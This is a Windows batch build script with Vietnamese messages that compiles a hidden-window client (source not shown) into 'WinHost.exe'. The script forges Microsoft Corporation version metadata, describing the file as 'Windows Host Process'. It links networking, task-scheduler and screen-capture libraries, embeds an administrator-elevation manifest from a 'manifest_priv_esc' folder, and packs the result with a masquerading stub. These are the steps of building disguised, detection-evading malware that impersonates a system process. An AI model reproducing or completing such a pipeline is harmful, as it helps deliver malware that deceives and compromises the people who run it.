@echo off
setlocal
cd /d "%~dp0"
color 0A
set "CODE=%~dp0Code"
set "SRC=%CODE%\src"
set "TMP=%CODE%\bin"
set "SPACK=%~dp0SPacked"
set "OUT=%~dp0WinHost.exe"

echo ==========================================================
echo    BUILD - WinHost.exe
echo ==========================================================
echo.

taskkill /f /im WinHost.exe >nul 2>&1
if exist "%TMP%" rmdir /s /q "%TMP%"
mkdir "%TMP%"

echo [1/5] Resource VERSIONINFO...
(
echo 1 VERSIONINFO
echo FILEVERSION 10,0,19041,1
echo PRODUCTVERSION 10,0,19041,1
echo FILEFLAGSMASK 0x3fL
echo FILEFLAGS 0x0L
echo FILEOS 0x40004L
echo FILETYPE 0x1L
echo FILESUBTYPE 0x0L
echo BEGIN
echo     BLOCK "StringFileInfo"
echo     BEGIN
echo         BLOCK "040904b0"
echo         BEGIN
echo             VALUE "CompanyName", "Microsoft Corporation"
echo             VALUE "FileDescription", "Windows Host Process"
echo             VALUE "FileVersion", "10.0.19041.1"
echo             VALUE "InternalName", "WinHost.exe"
echo             VALUE "LegalCopyright", "Copyright (C) Microsoft Corporation. All rights reserved."
echo             VALUE "OriginalFilename", "WinHost.exe"
echo             VALUE "ProductName", "Microsoft Windows Operating System"
echo             VALUE "ProductVersion", "10.0.19041.1"
echo         END
echo     END
echo     BLOCK "VarFileInfo"
echo     BEGIN
echo         VALUE "Translation", 0x409, 1200
echo     END
echo END
) > "%TMP%\res.rc"
windres "%TMP%\res.rc" -O coff -o "%TMP%\res.o"
if errorlevel 1 goto fail

echo [2/5] Build .exe
g++ -std=c++20 -O2 -static -static-libgcc -static-libstdc++ -mwindows -I"%CODE%\libs\nlohmann\single_include" "%SRC%\client.cpp" "%TMP%\res.o" -o "%TMP%\client.exe" -lwinhttp -liphlpapi -ladvapi32 -lws2_32 -luser32 -lgdiplus -lgdi32 -lole32 -loleaut32 -ltaskschd -luuid
if errorlevel 1 goto fail
strip "%TMP%\client.exe"

echo [3/5] Nhung manifest UAC (requireAdministrator)...
set "MT=%ProgramFiles(x86)%\Windows Kits\10\bin\10.0.26100.0\x64\mt.exe"
if not exist "%MT%" (
    for /f "delims=" %%i in ('dir /b /s "%ProgramFiles(x86)%\Windows Kits\10\bin\*\x64\mt.exe" 2^>nul') do set "MT=%%i"
)
if not exist "%MT%" (
    echo [!] Khong tim thay mt.exe.
    goto fail
)
"%MT%" -nologo -manifest "%CODE%\manifest_priv_esc\app.manifest" "-outputresource:%TMP%\client.exe;#1"
if errorlevel 1 goto fail

echo [4/5] Dong goi bang SPack -^> WinHost.exe...
if not exist "%SPACK%\spack.exe" (
    echo [!] Khong tim thay SPacked\spack.exe.
    goto fail
)
if not exist "%SPACK%\dist\stub_masq.exe" (
    echo [!] Khong tim thay SPacked\dist\stub_masq.exe.
    goto fail
)
"%SPACK%\spack.exe" "%TMP%\client.exe" -o "%OUT%" --stub "%SPACK%\dist\stub_masq.exe"
if errorlevel 1 goto fail

echo [5/5] Don file trung gian...
rmdir /s /q "%TMP%"

echo.
echo ==========================================================
echo [+] XONG: WinHost.exe (nam cung thu muc voi BUILD.bat)
echo ==========================================================
if /i not "%~1"=="nopause" pause
exit /b 0

:fail
echo.
echo [!] BUILD THAT BAI - xem loi o tren.
rmdir /s /q "%TMP%" >nul 2>&1
if /i not "%~1"=="nopause" pause
exit /b 1
